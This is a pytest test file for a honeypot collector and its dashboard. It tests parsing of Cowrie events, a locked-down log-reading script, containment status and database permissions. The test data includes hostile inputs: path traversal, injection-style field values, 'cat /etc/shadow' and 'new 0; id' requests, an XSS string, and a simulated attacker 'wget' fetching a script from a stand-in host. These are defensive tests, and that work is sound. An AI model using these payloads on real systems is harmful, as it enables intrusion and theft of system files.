import hashlib
import json
import os
import pathlib
import subprocess
from datetime import datetime, timedelta, timezone

import psycopg
import pytest
from honeypot_collector.clean import Rejected, clean_text, parse
from honeypot_collector.flowlogs import count_outbound
from honeypot_collector.geo import Countries
from honeypot_collector.pull import parse_reply
from honeypot_collector.store import delete_old, get_position, save_chunk

NOW = datetime.now(timezone.utc)
READ_LOG = pathlib.Path(__file__).parents[2] / "sensor/read-log"
HEADER = {"file_id": "a" * 32, "next": 10, "disk_used_pct": 5, "uptime_s": 100}


def ev(eventid, session="s1", ts=None, **kw):
    return {"eventid": eventid, "session": session, "src_ip": "203.0.113.5", "protocol": "ssh",
            "timestamp": (ts or NOW - timedelta(minutes=2)).isoformat(), **kw}


def body(*events):
    return b"".join(json.dumps(e).encode() + b"\n" for e in events)


@pytest.mark.parametrize("bad", [
    b"not json", b"[1]", b"[" * 60000, b"x" * 70000,
    json.dumps(ev("cowrie.login.failed", session="../../etc")).encode(),
    json.dumps({**ev("cowrie.login.failed"), "src_ip": "1.2.3.4; DROP"}).encode(),
    json.dumps({**ev("cowrie.login.failed"), "src_ip": 16909060}).encode(),
    json.dumps({**ev("cowrie.login.failed"), "timestamp": "2099-01-01T00:00:00Z"}).encode(),
    json.dumps({**ev("cowrie.login.failed"), "timestamp": "2026-01-01T00:00:00"}).encode(),
    json.dumps(ev("cowrie.session.file_upload", shasum="../x")).encode(),
    json.dumps(ev("cowrie.session.closed", duration_ms=1e400)).encode(),
    json.dumps({**ev("cowrie.session.connect"), "protocol": "http"}).encode(),
])
def test_bad_lines_are_rejected(bad):
    with pytest.raises(Rejected):
        parse(bad)


def test_unknown_events_and_fields_are_dropped():
    assert parse(json.dumps(ev("cowrie.something.new")).encode()) is None
    assert parse(json.dumps(ev("cowrie.command.input", input="ls", extra="x")).encode())["data"] == {"input": "ls"}


def test_text_is_made_visible_and_short():
    assert clean_text("a\x00b\x1b[31m\u202e\ud800") == "a\\u0000b\\u001b[31m\\u202e\\ud800"
    assert len(clean_text("x" * 9999)) == 513


def test_reply_header_must_match_body():
    good = json.dumps({**HEADER, "next": 4}).encode() + b"\nabc\n"
    assert parse_reply(good, 0, "")[1] == b"abc\n"
    for reply in (b"", b"[]\n", good + b"more\n", json.dumps({**HEADER, "next": -1}).encode() + b"\n",
                  json.dumps({**HEADER, "next": 4, "disk_used_pct": 500}).encode() + b"\nabc\n"):
        with pytest.raises(ValueError):
            parse_reply(reply, 0, "")


def test_outbound_ignores_replies_to_visitors():
    lines = ["1 10.0.0.5 22 50111 6 ACCEPT egress", "1 10.0.0.5 41000 443 6 REJECT egress",
             "1 10.0.0.5 41001 443 6 ACCEPT egress", "1 203.0.113.9 5555 22 6 ACCEPT ingress",
             "1 10.0.0.5 22 53 17 ACCEPT egress", "- - - - - - -"]
    assert count_outbound(lines, [22, 23, 52022]) == (2, 1)


def read_log(log, request):
    out = subprocess.run([str(READ_LOG)], capture_output=True,
                         env={**os.environ, "COWRIE_LOG": str(log), "SSH_ORIGINAL_COMMAND": request})
    if out.returncode:
        return None
    head, _, rest = out.stdout.partition(b"\n")
    return json.loads(head), rest


def test_read_log_follows_rotation_and_rebuilds(tmp_path):
    log = tmp_path / "cowrie.json"
    assert read_log(log, "new 0")[1] == b""
    log.write_bytes(b'{"n":1}\n{"n":2}\n{"half')
    h, data = read_log(log, "new 0")
    assert data == b'{"n":1}\n{"n":2}\n'
    assert h["file_id"] == hashlib.sha256(b'{"n":1}\n').hexdigest()[:32]
    log.write_bytes(b'{"n":1}\n{"n":2}\n{"n":3}\n')
    log.rename(tmp_path / "cowrie.json.2026-12-30")
    log.write_bytes(b'{"n":4}\n')
    h, data = read_log(log, f"{h['file_id']} {h['next']}")
    assert data == b'{"n":3}\n'
    h, data = read_log(log, f"{h['file_id']} {h['next']}")
    assert data == b'{"n":4}\n'
    assert read_log(log, f"{h['file_id']} {h['next']}")[1] == b""
    assert read_log(log, f"{'f' * 32} 999")[1] == b'{"n":1}\n{"n":2}\n{"n":3}\n'  # rebuilt sensor


@pytest.mark.parametrize("request_", ["", "cat /etc/shadow", "new 0; id", "../x 0", "new -1", "new 0\n"])
def test_read_log_refuses_other_commands(tmp_path, request_):
    assert read_log(tmp_path / "cowrie.json", request_) is None


@pytest.fixture
def client(urls, monkeypatch):
    monkeypatch.setenv("DATABASE_URL", urls["dashboard"])
    monkeypatch.setenv("WEB_DIR", "/nonexistent")
    import importlib

    import main
    from fastapi.testclient import TestClient
    with TestClient(importlib.reload(main).app) as c:
        yield c


def seed(url):
    script = "<script>alert(1)</script>"
    with psycopg.connect(url, autocommit=True) as c:
        save_chunk(c, "sensor-1", HEADER, body(
            ev("cowrie.session.connect", dst_port=2222),
            ev("cowrie.login.failed", username=script, password="a\x00b"),
            ev("cowrie.login.success", username="root", password="123456"),
            ev("cowrie.command.input", input="wget http://198.51.100.2/x.sh"),
            ev("cowrie.session.file_download.failed", url="http://198.51.100.2/x.sh"),
            ev("cowrie.session.file_upload", filename="a.bin", shasum="b" * 64),
            ev("cowrie.session.closed", duration_ms=1000),
            {**ev("cowrie.session.connect", "s2"), "protocol": "telnet"},
            ev("cowrie.command.input", "never-connected", input="ls"),
        ) + b"garbage\n", country=lambda ip: "NL")
    return script


def test_end_to_end(urls, client):
    script = seed(urls["collector"])
    d = client.get("/api/overview").json()
    assert d["totals"] == {"connections": 2, "sources": 1, "logins": 1, "command_sessions": 1, "files": 1}
    assert sum(b["ssh"] for b in d["buckets"]) == 1 and len(d["buckets"]) == 24
    assert d["commands"][0]["name"] == "wget hxxp://198.51.100.2/x.sh"
    assert {o["name"] for o in d["outcomes"]} == {"Uploaded a file", "Connected only"}
    assert d["countries"] == [{"code": "NL", "n": 2, "sources": 1}]
    assert d["health"]["rejected"] == 1
    assert "New file captured" in {a["title"] for a in d["alerts"]}
    week = client.get("/api/overview?range=7d&service=telnet").json()
    assert week["totals"]["connections"] == 1 and len(week["buckets"]) == 7
    sessions = client.get("/api/sessions?service=ssh").json()
    assert sessions[0]["login"] == "root / 123456"
    r = client.get("/api/sessions/sensor-1/s1")
    assert any(script in line["text"] for line in r.json())  # kept as text; the page escapes it
    assert r.headers["content-type"] == "application/json"
    assert "script-src 'self'" in r.headers["content-security-policy"]
    assert client.get("/api/sessions/sensor-1/nope").status_code == 404
    assert client.get("/api/overview?service=x").status_code == 422
    assert client.post("/api/overview").status_code == 405


def test_country_lookup_fails_quietly(tmp_path):
    c = Countries(str(tmp_path / "none.mmdb"))
    c.refresh()
    assert c("203.0.113.5") is None  # no file yet
    (tmp_path / "none.mmdb").write_bytes(b"broken")
    c.refresh()
    assert c("203.0.113.5") is None

    class Fake:
        def __init__(self, record):
            self.record = record

        def get(self, ip):
            return self.record
    for record, want in (({"country": {"iso_code": "DE"}}, "DE"), ({"country": {"iso_code": "<b>"}}, None),
                         ({}, None), (None, None)):
        c.reader = Fake(record)
        assert c("203.0.113.5") == want


def test_contained_needs_evidence(urls, client):
    def status():
        return client.get("/api/overview").json()["health"]["status"]
    assert status() == "unknown"
    seed(urls["collector"])
    assert status() == "unknown"  # logs alone prove nothing
    with psycopg.connect(urls["collector"], autocommit=True) as c:
        c.execute("INSERT INTO egress VALUES (now() - interval '2 hours', 'sensor-1', 0, 4)")
        assert status() == "unknown"  # too old
        c.execute("INSERT INTO egress VALUES (now(), 'sensor-1', 0, 1)")
        assert status() == "contained"
        c.execute("INSERT INTO egress VALUES (now() - interval '3 days', 'sensor-1', 1, 0)")
        assert status() == "breach"


def test_position_is_saved_and_old_data_goes(urls):
    seed(urls["collector"])
    with psycopg.connect(urls["collector"], autocommit=True) as c:
        assert get_position(c, "sensor-1") == ("a" * 32, 10)
        c.execute("UPDATE sessions SET started = now() - interval '91 days' WHERE session = 's1'")
        delete_old(c, 90)
        assert c.execute("SELECT count(*) FROM events WHERE session = 's1'").fetchone()[0] == 0
        assert c.execute("SELECT count(*) FROM files_seen").fetchone()[0] == 1


def test_dashboard_login_cannot_write(urls):
    with psycopg.connect(urls["dashboard"], autocommit=True) as c:
        c.execute("SET default_transaction_read_only = off")  # an attacker would try this
        with pytest.raises(psycopg.errors.InsufficientPrivilege):
            c.execute("DELETE FROM events")
